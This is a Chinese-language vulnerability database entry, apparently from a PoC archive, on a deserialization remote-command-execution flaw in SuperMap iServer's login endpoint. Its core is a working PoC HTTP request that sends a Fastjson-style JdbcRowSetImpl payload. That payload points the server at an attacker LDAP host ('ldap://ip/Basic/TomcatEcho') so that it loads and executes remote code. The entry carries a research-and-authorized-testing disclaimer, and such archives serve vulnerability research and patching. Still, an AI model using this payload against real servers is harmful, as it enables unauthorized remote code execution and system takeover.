---
title: SuperMap-iServer login 远程命令执行漏洞
cve: ''
severity: 高危
type: 反序列化漏洞
vendor: ''
product: SuperMap iServer
published: '2024-08-28 14:57:40'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/b8bc1ff5-9f61-49e1-bdaf-bcaf6a8306de
biupoc_url: https://poc.biu.life/ti/6Kga7G89kVDk1rE7VV-OGXiFybxdlA_OB7VJq69iHU1nLpKtYqL9OKuKJ9jPVCHhuPv1XXBrDF89lpaVOR7NJQV97z5k06mWsec
references:
- http://ask.supermap.com/107344
- https://zone.ci/vulns/msec/307886.html
- https://www.cnvd.org.cn/flaw/show/CNVD-2022-20203
- https://avd.aliyun.com/detail?id=AVD-2024-1705920
- https://avd.aliyun.com/detail?id=AVD-2025-1805628
- https://www.cnvd.org.cn/flaw/show/CNVD-2025-14393
---

# SuperMap-iServer login 远程命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/6Kga7G89kVDk1rE7VV-OGXiFybxdlA_OB7VJq69iHU1nLpKtYqL9OKuKJ9jPVCHhuPv1XXBrDF89lpaVOR7NJQV97z5k06mWsec) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：反序列化漏洞
- **影响产品**：SuperMap iServer
- **收录日期**：2024-08-28 14:57:40
- **PoC 状态**：Public

## 描述

反序列化漏洞主要发生在应用程序未对用户输入的序列化字符串进行充分检查的情况下，攻击者可以通过构造恶意的序列化数据来进行攻击，从而控制应用程序的行为，执行任意代码，访问或修改敏感数据，甚至可能导致整个系统的控制权被攻陷。

## PoC

```http
POST /iserver/services/security/login.json HTTP/1.1
Host: 
Content-Type: application/json

{
"rasdnd1": {
    "@type": "java.lang.Class", 
    "val": "com.sun.rowset.JdbcRowSetImpl"
}, 
"randfd2": {
    "@type": "com.sun.rowset.JdbcRowSetImpl", 
    "dataSourceName": "ldap://ip/Basic/TomcatEcho", 
    "autoCommit": true
}
}
```

独立文件：[`pocs/2024/2024_supermap-iserver-login-远程命令执行漏洞.http`](../../pocs/2024/2024_supermap-iserver-login-远程命令执行漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/b8bc1ff5-9f61-49e1-bdaf-bcaf6a8306de
- http://ask.supermap.com/107344
- https://zone.ci/vulns/msec/307886.html
- https://www.cnvd.org.cn/flaw/show/CNVD-2022-20203
- https://avd.aliyun.com/detail?id=AVD-2024-1705920
- https://avd.aliyun.com/detail?id=AVD-2025-1805628
- https://www.cnvd.org.cn/flaw/show/CNVD-2025-14393
